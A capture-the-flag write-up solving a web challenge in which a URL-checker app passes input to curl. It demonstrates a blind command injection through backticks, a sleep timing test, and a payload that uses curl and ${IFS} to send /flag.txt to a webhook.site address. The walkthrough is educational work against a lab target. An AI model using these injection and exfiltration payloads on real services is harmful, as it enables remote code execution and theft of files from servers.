# Blackout

**Difficulty:** Medium | **Points:** 150 | **Category:** Web

---

## Overview

A network utility tool with no source code provided. The objective is to find and exploit a vulnerability to retrieve the flag.

## Reconnaissance

Visiting the target, we find a simple URL checker — enter a URL and the app tells you if it's reachable or not.

![Homepage](screenshots/01-homepage.png)

### Testing basic functionality

Let's start with a normal URL to understand how the app behaves:

- Input: `http://google.com`
- Response: **Reachable**

![Reachable response](screenshots/02-reachable.png)

The app fetches the URL and reports whether the target responded. This immediately suggests the backend is making HTTP requests on our behalf — a classic setup for Server-Side Request Forgery (SSRF).

### Testing for SSRF

The natural next step is to try internal addresses:

- `http://127.0.0.1` → **Invalid request**
- `http://localhost` → **Invalid request**
- `http://169.254.169.254` → **Invalid request**
- `http://10.0.0.1` → **Invalid request**

![SSRF blocked](screenshots/03-ssrf-blocked.png)

Every private IP is blocked. The app has an IP blocklist. At this point, many players will go down a rabbit hole trying to bypass the SSRF filter — hex encoding, DNS rebinding, IPv6 mapping, URL parser tricks. All dead ends. The filter is solid.

### Changing perspective — what tool is making the request?

This is where methodology matters. Instead of brute-forcing filter bypasses, ask a different question: **how is the backend actually making this request?**

To find out, we can use a **webhook** — a service that gives you a unique URL and logs every request that hits it. [webhook.site](https://webhook.site) is perfect for this. You generate a URL, submit it in the checker, and inspect what arrives on the other end.

We submit our webhook URL and check what we receive:

![Webhook reveals curl](screenshots/04-webhook.png)

The incoming request shows:

```
User-Agent: curl/8.24.0
```

This changes everything. The backend isn't using a library like `requests` or `file_get_contents()` — it's **shelling out to `curl`** as a system command. That means our input is likely being concatenated into something like:

```bash
curl -s <our_input>
```

If that's the case, this isn't an SSRF challenge at all. It's **command injection**.

## Identifying the vulnerability

### Understanding blind command injection

Command injection happens when user input is passed directly into a shell command without proper sanitization. If the backend runs:

```bash
curl -s http://google.com
```

And we control the URL, we could try to break out of the curl command and run our own:

```bash
curl -s http://google.com; whoami        # semicolon — run a second command
curl -s http://google.com | id           # pipe — pipe output
curl -s http://google.com & id           # background — run in parallel
curl -s http://google.com`id`            # backtick — command substitution
```

### Testing injection characters

Let's try them one by one:

- `http://google.com; whoami` → **Invalid request**
- `http://google.com | id` → **Invalid request**
- `http://google.com & id` → **Invalid request**

The filter catches `;`, `|`, and `&`. But what about backticks?

- `` http://google.com`id` `` → **Unreachable**

![Backtick injection](screenshots/05-unreachable-backtick.png)

That's the signal. Every filtered attempt returned "Invalid request" — meaning the filter caught it **before** the input reached the shell. But the backtick payload returned "Unreachable" — a completely different response.

Here's what happened under the hood:

```bash
curl -s http://google.com`id`
# The shell evaluates `id` first → returns "uid=33(www-data)..."
# curl then tries to resolve: http://google.comuid=33(www-data)...
# That's not a valid URL → curl fails → app says "Unreachable"
```

The command **executed**. The output just got swallowed by curl. This is **blind command injection** — we can run commands, but we can't see their output directly.

### Confirming blind RCE with timing

Before going further, we need to confirm we have real code execution, not just a URL parsing quirk. The classic test for blind injection is a **sleep command** — if the response is delayed, the command ran.

But there's a problem: `sleep 5` has a space, and spaces might be filtered. In shell, `${IFS}` is a variable that expands to a space (IFS = Internal Field Separator). So:

```
http://google.com`sleep${IFS}5`
```

The response took ~5 seconds instead of the usual instant reply. Confirmed — we have blind remote code execution.

## Exploitation

### Exfiltrating the flag

We have RCE but it's blind — no output comes back to us. We need **out-of-band (OOB) exfiltration**: make the server send the flag to a server we control.

The idea: use `curl` (which we know is on the system) to send a request to our webhook, with the flag embedded in the URL path:

```bash
curl https://webhook.site/YOUR_ID/$(cat /flag.txt)
```

`$(...)` is command substitution — the shell runs `cat /flag.txt`, takes its output, and puts it in the URL. Our webhook then logs a request to something like:

```
GET /RPCTF{1fs_f1lls_th3_g4p}
```

But we can't use spaces in our payload. So we replace every space with `${IFS}`:

```
http://google.com`curl${IFS}https://webhook.site/YOUR_ID/$(cat${IFS}/flag.txt)`
```

Breaking it down:
- `http://google.com` — passes the app's URL validation
- `` ` `` — opens backtick substitution (the shell runs everything inside)
- `curl${IFS}` — runs curl with a space after it
- `https://webhook.site/YOUR_ID/` — our webhook URL
- `$(cat${IFS}/flag.txt)` — nested substitution: reads the flag file and appends it to the URL path
- `` ` `` — closes the backtick

We submit the payload and check our webhook:

![Flag exfiltrated](screenshots/06-flag-exfil.png)

The flag appears in the request path.

## Flag

```
RPCTF{1fs_f1lls_th3_g4p}
```

## Key Takeaways

- **Don't get tunnel vision on the first vulnerability you suspect.** The URL checker screams SSRF, and the IP blocklist reinforces that assumption. Many players spent their time trying SSRF bypasses when the real bug was command injection. When your first theory hits a wall, step back and re-evaluate.

- **Use a webhook to understand the backend.** Submitting a webhook URL took 10 seconds and immediately revealed `curl` in the User-Agent. That single piece of information shifted the entire approach from SSRF to command injection. Always fingerprint the backend before attacking it.

- **Pay attention to response differences.** "Invalid request" vs "Unreachable" told us exactly where the filter boundary was. Invalid = caught by the filter. Unreachable = reached the shell but curl failed. That distinction is what confirmed the backtick injection worked.

- **`${IFS}` is your best friend for space-restricted injection.** When spaces are filtered, the shell's Internal Field Separator variable (`${IFS}`) expands to a whitespace character. This is a standard technique for command injection in restricted environments.

- **Blind RCE requires OOB exfiltration.** When you can execute commands but can't see output, you have three main options: timing-based confirmation (sleep), DNS exfiltration (embed data in a DNS lookup), or HTTP exfiltration (curl the data to your server). HTTP exfil with a webhook is the simplest and most reliable.
